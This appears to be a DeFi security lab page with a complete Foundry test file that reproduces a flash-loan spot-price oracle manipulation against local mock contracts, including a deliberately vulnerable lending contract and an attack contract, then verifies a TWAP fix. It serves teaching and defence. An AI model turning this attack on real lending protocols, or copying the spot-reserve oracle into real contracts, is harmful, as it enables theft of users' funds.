---
title: "Lab W3-04: Flash Loan Spot Oracle Manipulation & TWAP Remediation"
linkTitle: "Lab W3-04: Flash Loan Oracle"
weight: 90
description: "Hands-on DeFi security lab: reproduce an atomic flash-loan spot price oracle manipulation against a local mock AMM and lending market, then verify TWAP remediation in Foundry."
category: "Web3 Security"
tags:
  - "web3"
  - "lab"
  - "defi"
  - "flash-loans"
  - "oracle-manipulation"
  - "twap"
---

## 1. Lab ID and Title

- **Lab ID:** `W3-04`
- **Title:** Flash Loan Spot Oracle Manipulation & TWAP Remediation
- **Study Area:** [03. DeFi Security](/web3/defi-security/)

## 2. Difficulty

Intermediate → Advanced

## 3. Estimated Duration

60–75 minutes

## 4. Learning Objectives

1. Trace exact Constant Product AMM ($x \cdot y = k$) reserve distortion inside a single atomic transaction.
2. Execute a zero-upfront-capital **flash loan + spot oracle manipulation** PoC against a local mock lending protocol.
3. Implement and validate a **Time-Weighted Average Price (TWAP)** oracle that neutralizes same-block price distortion.

## 5. Prerequisites

- Read [01. AMM Mechanics](/web3/defi-security/01-amm-mechanics-and-pricing/) and [02. Oracle Manipulation & Flash Loans](/web3/defi-security/02-oracle-manipulation-and-flash-loans/).
- Working Foundry (`forge`) installation.

## 6. Lab Environment

- **Toolchain:** Foundry (`forge` v1.10.1, Solc 0.8.x).
- **Network:** 100% local offline simulation using mock tokens (`TKA`, `TKB`), `MockAMM`, `MockFlashLender`, `SpotOracleLending`, and `TwapOracleLending`.
- **Authorization:** Runs exclusively on locally deployed educational contracts.

## 7. Scenario

A DeFi lending protocol accepts `TKA` as collateral at a 50% Loan-to-Value (LTV) ratio to borrow `TKB`. To save gas, its `SpotOracleLending` contract reads instantaneous spot reserves (`reserveB / reserveA`) from a 100 `TKA` : 100 `TKB` constant-product AMM pool (fair market price: `1 TKB/TKA`). Using a local `400 TKB` flash loan, demonstrate how an unprivileged caller can inflate `TKA`'s reported price by 25× and over-borrow `250 TKB` against only `20 TKA` of collateral (fair max borrow: `10 TKB`), then prove that `TwapOracleLending` defeats the attack.

## 8. Technical Background

- Initial pool: $x = 100\text{ TKA}$, $y = 100\text{ TKB}$, $P_{\text{spot}} = 1.0\text{ TKB/TKA}$.
- Flash-borrowing `400 TKB` and swapping into the AMM yields $\Delta x = \frac{100 \times 400}{100 + 400} = 80\text{ TKA}$.
- Post-swap reserves become $x' = 20\text{ TKA}$, $y' = 500\text{ TKB}$, spiking $P'_{\text{spot}} = \frac{500}{20} = 25\text{ TKB/TKA}$!
- Depositing `20 TKA` collateral now authorizes `20 * 25 * 50% = 250 TKB` in borrows. Swapping the remaining `60 TKA` back returns `375 TKB`, allowing full `400 TKB` flash loan repayment with **225 TKB net illicit profit** (`250 + 375 - 400`).

## 9. Step-by-Step Instructions

### Step 1: Initialize the Lab Workspace & Create `test/Lab04Oracle.t.sol`

Create an isolated Foundry project (`forge init` automatically creates `src/`, `test/`, `lib/forge-std/`, and `foundry.toml`):

```bash
mkdir -p ~/web3-labs/lab-w3-04 && cd ~/web3-labs/lab-w3-04
forge init --no-git --force .
```

Now create `~/web3-labs/lab-w3-04/test/Lab04Oracle.t.sol` inside the generated `test/` folder:

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Test.sol";

contract MockToken {
    string public symbol;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    constructor(string memory _symbol) { symbol = _symbol; }
    function mint(address to, uint256 amount) external { balanceOf[to] += amount; }
    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }
    function transfer(address to, uint256 amount) external returns (bool) {
        require(balanceOf[msg.sender] >= amount, "Insufficient");
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }
    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(balanceOf[from] >= amount, "Insufficient");
        require(allowance[from][msg.sender] >= amount, "Allowance");
        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract MockAMM {
    MockToken public immutable tokenA;
    MockToken public immutable tokenB;
    uint256 public reserveA;
    uint256 public reserveB;
    uint256 public priceACumulative;
    uint256 public lastTimestamp;

    constructor(MockToken _a, MockToken _b) {
        tokenA = _a;
        tokenB = _b;
        lastTimestamp = block.timestamp;
    }

    function _updateAccumulator() internal {
        uint256 elapsed = block.timestamp - lastTimestamp;
        if (elapsed > 0 && reserveA > 0) {
            priceACumulative += ((reserveB * 1e18) / reserveA) * elapsed;
            lastTimestamp = block.timestamp;
        }
    }

    function addLiquidity(uint256 amtA, uint256 amtB) external {
        _updateAccumulator();
        require(tokenA.transferFrom(msg.sender, address(this), amtA));
        require(tokenB.transferFrom(msg.sender, address(this), amtB));
        reserveA += amtA;
        reserveB += amtB;
    }

    function swapBForA(uint256 amtBIn) external returns (uint256 amtAOut) {
        _updateAccumulator();
        require(tokenB.transferFrom(msg.sender, address(this), amtBIn));
        amtAOut = (reserveA * amtBIn) / (reserveB + amtBIn);
        reserveB += amtBIn;
        reserveA -= amtAOut;
        require(tokenA.transfer(msg.sender, amtAOut));
    }

    function swapAForB(uint256 amtAIn) external returns (uint256 amtBOut) {
        _updateAccumulator();
        require(tokenA.transferFrom(msg.sender, address(this), amtAIn));
        amtBOut = (reserveB * amtAIn) / (reserveA + amtAIn);
        reserveA += amtAIn;
        reserveB -= amtBOut;
        require(tokenB.transfer(msg.sender, amtBOut));
    }

    function getSpotPriceAInB() external view returns (uint256) {
        return (reserveB * 1e18) / reserveA;
    }

    function currentCumulativePriceA() external view returns (uint256) {
        uint256 elapsed = block.timestamp - lastTimestamp;
        if (elapsed == 0 || reserveA == 0) return priceACumulative;
        return priceACumulative + ((reserveB * 1e18) / reserveA) * elapsed;
    }
}

interface IFlashCallback {
    function onFlashLoan(uint256 amount) external;
}

contract MockFlashLender {
    MockToken public immutable token;
    constructor(MockToken _token) { token = _token; }

    function flashLoan(uint256 amount, address receiver) external {
        uint256 beforeBal = token.balanceOf(address(this));
        require(beforeBal >= amount, "Insufficient liquidity");
        require(token.transfer(receiver, amount));
        IFlashCallback(receiver).onFlashLoan(amount);
        require(token.balanceOf(address(this)) >= beforeBal, "Flash loan not repaid");
    }
}

contract SpotOracleLending {
    MockToken public immutable collateralToken;
    MockToken public immutable borrowToken;
    MockAMM public immutable amm;
    mapping(address => uint256) public collateral;

    constructor(MockToken _col, MockToken _bor, MockAMM _amm) {
        collateralToken = _col; borrowToken = _bor; amm = _amm;
    }

    function depositCollateral(uint256 amt) external {
        require(collateralToken.transferFrom(msg.sender, address(this), amt));
        collateral[msg.sender] += amt;
    }

    function borrow(uint256 amtB) external {
        uint256 spotPrice = amm.getSpotPriceAInB();
        uint256 maxBorrow = (collateral[msg.sender] * spotPrice * 50) / (100 * 1e18);
        require(amtB <= maxBorrow, "Exceeds LTV");
        require(borrowToken.transfer(msg.sender, amtB));
    }
}

contract TwapOracleLending {
    MockToken public immutable collateralToken;
    MockToken public immutable borrowToken;
    MockAMM public immutable amm;
    uint256 public obsCumulative;
    uint256 public obsTimestamp;
    uint256 public constant MIN_TWAP_WINDOW = 10 minutes;
    mapping(address => uint256) public collateral;

    constructor(MockToken _col, MockToken _bor, MockAMM _amm) {
        collateralToken = _col; borrowToken = _bor; amm = _amm;
        obsCumulative = _amm.currentCumulativePriceA();
        obsTimestamp = block.timestamp;
    }

    function depositCollateral(uint256 amt) external {
        require(collateralToken.transferFrom(msg.sender, address(this), amt));
        collateral[msg.sender] += amt;
    }

    function getTwapPriceAInB() public view returns (uint256) {
        uint256 elapsed = block.timestamp - obsTimestamp;
        require(elapsed >= MIN_TWAP_WINDOW, "TWAP window too short");
        return (amm.currentCumulativePriceA() - obsCumulative) / elapsed;
    }

    function borrow(uint256 amtB) external {
        uint256 twapPrice = getTwapPriceAInB();
        uint256 maxBorrow = (collateral[msg.sender] * twapPrice * 50) / (100 * 1e18);
        require(amtB <= maxBorrow, "Exceeds LTV");
        require(borrowToken.transfer(msg.sender, amtB));
    }
}

contract SpotOracleAuditScenario is IFlashCallback {
    MockToken public immutable tokenA;
    MockToken public immutable tokenB;
    MockAMM public immutable amm;
    MockFlashLender public immutable lender;
    SpotOracleLending public immutable spotMarket;

    constructor(
        MockToken _a, MockToken _b, MockAMM _amm,
        MockFlashLender _lender, SpotOracleLending _spot
    ) {
        tokenA = _a; tokenB = _b; amm = _amm; lender = _lender; spotMarket = _spot;
    }

    function executeScenario(uint256 flashAmtB) external {
        lender.flashLoan(flashAmtB, address(this));
    }

    function onFlashLoan(uint256 amount) external override {
        require(msg.sender == address(lender), "Unauthorized callback");
        tokenB.approve(address(amm), amount);
        uint256 boughtA = amm.swapBForA(amount);

        uint256 colAmt = 20 ether;
        tokenA.approve(address(spotMarket), colAmt);
        spotMarket.depositCollateral(colAmt);
        spotMarket.borrow(250 ether);

        uint256 remainingA = boughtA - colAmt;
        tokenA.approve(address(amm), remainingA);
        amm.swapAForB(remainingA);
        require(tokenB.transfer(address(lender), amount), "Repay failed");
    }
}

contract Lab04OracleTest is Test {
    MockToken tokenA;
    MockToken tokenB;
    MockAMM amm;
    MockFlashLender lender;
    SpotOracleLending spotMarket;
    TwapOracleLending twapMarket;

    function setUp() public {
        vm.warp(1_000_000);
        tokenA = new MockToken("TKA");
        tokenB = new MockToken("TKB");
        amm = new MockAMM(tokenA, tokenB);
        lender = new MockFlashLender(tokenB);

        tokenA.mint(address(this), 100 ether);
        tokenB.mint(address(this), 100 ether);
        tokenA.approve(address(amm), 100 ether);
        tokenB.approve(address(amm), 100 ether);
        amm.addLiquidity(100 ether, 100 ether);

        tokenB.mint(address(lender), 500 ether);
        spotMarket = new SpotOracleLending(tokenA, tokenB, amm);
        twapMarket = new TwapOracleLending(tokenA, tokenB, amm);
        tokenB.mint(address(spotMarket), 400 ether);
        tokenB.mint(address(twapMarket), 400 ether);
    }

    function test_SpotOracleManipulationViaFlashLoan() public {
        SpotOracleAuditScenario sim = new SpotOracleAuditScenario(
            tokenA, tokenB, amm, lender, spotMarket
        );
        sim.executeScenario(400 ether);
        assertGt(tokenB.balanceOf(address(sim)), 200 ether);
    }

    function test_TwapOracleNeutralizesSameBlockSkew() public {
        vm.warp(block.timestamp + 15 minutes);

        tokenB.mint(address(this), 400 ether);
        tokenB.approve(address(amm), 400 ether);
        uint256 boughtA = amm.swapBForA(400 ether);
        assertGt(amm.getSpotPriceAInB(), 20 ether);
        assertEq(twapMarket.getTwapPriceAInB(), 1 ether);

        tokenA.approve(address(twapMarket), 20 ether);
        twapMarket.depositCollateral(20 ether);
        assertGe(boughtA, 20 ether);

        vm.expectRevert("Exceeds LTV");
        twapMarket.borrow(11 ether);
        twapMarket.borrow(10 ether);
    }
}
```

### Step 2: Execute the Foundry Test Suite

```bash
forge test --match-path test/Lab04Oracle.t.sol -vv
```

## 10. Practical Tasks

1. Add a `0.3%` swap fee (`997 / 1000`) to `MockAMM` and recalculate the exact profitable borrow threshold.
2. Add a `0.09%` flash-loan fee to `MockFlashLender` and verify whether the spot-oracle attack remains profitable.
3. Add a multi-block manipulation test using `vm.warp(block.timestamp + 12)` after the swap to observe how slightly a single 12-second block moves a 15-minute TWAP.

## 11. Expected Output

Observed output from executing `Lab04Oracle.t.sol` locally with Foundry v1.10.1:

```text
Ran 2 tests for test/Lab04Oracle.t.sol:Lab04OracleTest
[PASS] test_SpotOracleManipulationViaFlashLoan() (gas: 1079952)
[PASS] test_TwapOracleNeutralizesSameBlockSkew() (gas: 478624)
Suite result: ok. 2 passed; 0 failed; 0 skipped
```

## 12. Analysis Questions

1. Why did `amm.getSpotPriceAInB()` spike above `20e18` while `twapMarket.getTwapPriceAInB()` remained exactly `1e18` inside the same block?
2. What residual risk remains if `TwapOracleLending` uses a 30-second TWAP window on a low-liquidity pool?
3. Why must `SpotOracleAuditScenario.onFlashLoan` verify `msg.sender == address(lender)`?

## 13. Remediation

- Never consume AMM spot reserves (`getReserves()` / `slot0`) as a collateral valuation oracle.
- Use decentralized price feeds (e.g., Chainlink with staleness, positivity, circuit-breaker, and L2 sequencer checks) or sufficiently deep multi-block **TWAP** oracles (e.g., 30-minute Uniswap V3 geometric TWAP) backed by deviation bounds.

## 14. References

- Uniswap V2 Oracle Design — [https://docs.uniswap.org/contracts/v2/concepts/core-concepts/oracles](https://docs.uniswap.org/contracts/v2/concepts/core-concepts/oracles)
- Chainlink Data Feeds Best Practices — [https://docs.chain.link/data-feeds/selecting-data-feeds](https://docs.chain.link/data-feeds/selecting-data-feeds)
- EIP-3156 Flash Loans — [https://eips.ethereum.org/EIPS/eip-3156](https://eips.ethereum.org/EIPS/eip-3156)
